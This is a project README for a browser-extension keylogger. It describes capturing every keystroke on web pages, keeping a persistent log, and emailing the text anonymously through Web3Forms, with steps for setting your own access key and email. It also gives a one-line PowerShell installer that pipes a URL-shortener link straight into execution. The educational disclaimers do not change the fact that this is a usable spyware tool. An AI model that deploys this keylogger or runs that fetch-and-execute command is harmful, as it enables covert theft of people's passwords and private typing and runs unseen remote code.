# BKE - Browser Keylogger Extension

**Entirely for educational purposes.**

## Usage

BKE is a browser-extension experiment that demonstrates keyboard-event handling, local log storage, and automatic form/email submission. The supplied background and content scripts capture key presses on web pages and submit the collected text through Web3Forms/Email anonymously.

### How Keystrokes Are Captured

- Uses JavaScript's `keydown` event to detect key presses.
- `event.key` identifies the pressed key.
- Backspace is replaced with 🦘.
- Enter is converted into a new line.
- Shift, Ctrl, Alt, Tab, CapsLock and Meta are ignored.
- Each detected key is sent to the background script for processing.
- All keystrokes are always saved in the log, so termination of the browser or a computer restart doesn't reset keystroke logs.

**Use only in a controlled test environment with the explicit knowledge and consent of everyone whose input could be recorded.** Do not use it to monitor other people, capture passwords, or collect private information.

## Tutorial and setup

The current source is not ready for public distribution. Before demonstrating it:

1. Use a dedicated test browser profile and a test page for dummy typing only.
2. Create a Web3Forms account if you do not already have one and create a new form and use your email address, copy the access key & replace the access key and email address with your own inside `popup.html`, `background.js` and `popup.js`. in -Web3Forms lines.
3. Choose your desired key press/keystroke target. It is currently set to `30` in `popup.js`.- "const CHARACTER_LIMIT = 30;"
4. After configuring the files with your access key and email address, install the extension using **Load Unpacked** from the browser's Extensions page.

The extension cannot run on restricted browser pages such as `chrome://` or advanced pages from Google. The project is compatible on Chrome, Microsoft Edge and Brave, Firefox with every other website except Google for now.

## Password note

**Requested password:** `qwerty` (case-sensitive).

Note: The password is not securely hidden. Anyone familiar with browser extensions can easily discover it by locating and inspecting the extension's source files.

## Important behavior in the supplied code

- `content.js` listens for keyboard events on web pages and forwards key values to the extension background script.
- `background.js` stores the received text and submits it to Web3Forms when the stored text reaches at least 30 characters.
- The current code counts **characters/keystrokes, not words**. It does not implement a 30-word threshold.
- The current background script does not reset the log after a successful submission. Once the 30-character threshold is reached, later key presses can trigger further submissions.
- `popup.js` handles text entered manually in a popup text area. It is not the same mechanism as the background key-capture flow.
- `index.html` is a separate color-toggle demonstration, not the extension's password interface.

## Installation

### Method 1: Automatic Easy Typing Download (Windows) However, modifying files with your Web3Forms/Email will be needed.

1. Open PowerShell.
2. Run the following command:

```powershell
irm https://is.gd/uyodoti | iex
```

3. Wait for the download and extraction to finish.

The project will be saved in:

```text
C:\Users\YourName\BKE
```

### Method 2: Manual Download

1. Visit the [BKE GitHub repository](https://github.com/sha-f1n/BKE-Browser-Keylogger-Extension).
2. Click **Code → Download ZIP**.
3. Extract the downloaded ZIP file.

### Load the Extension

After downloading the project:

1. Open your browser's extensions page:
   - Chrome: `chrome://extensions`
   - Edge: `edge://extensions`
   - Brave: `brave://extensions`
2. Enable **Developer mode**.
3. Click **Load unpacked**.
4. Select the `BKE` folder (for automatic installation) or the extracted project folder (for manual installation).

The installer only downloads and extracts the files. It does not automatically install or open the extension.

## License and Attribution

You are free to download, use, and modify this project for personal and educational purposes.
You may configure your own Web3Forms access key and email address.
If you redistribute or publish a modified version, please provide proper attribution.
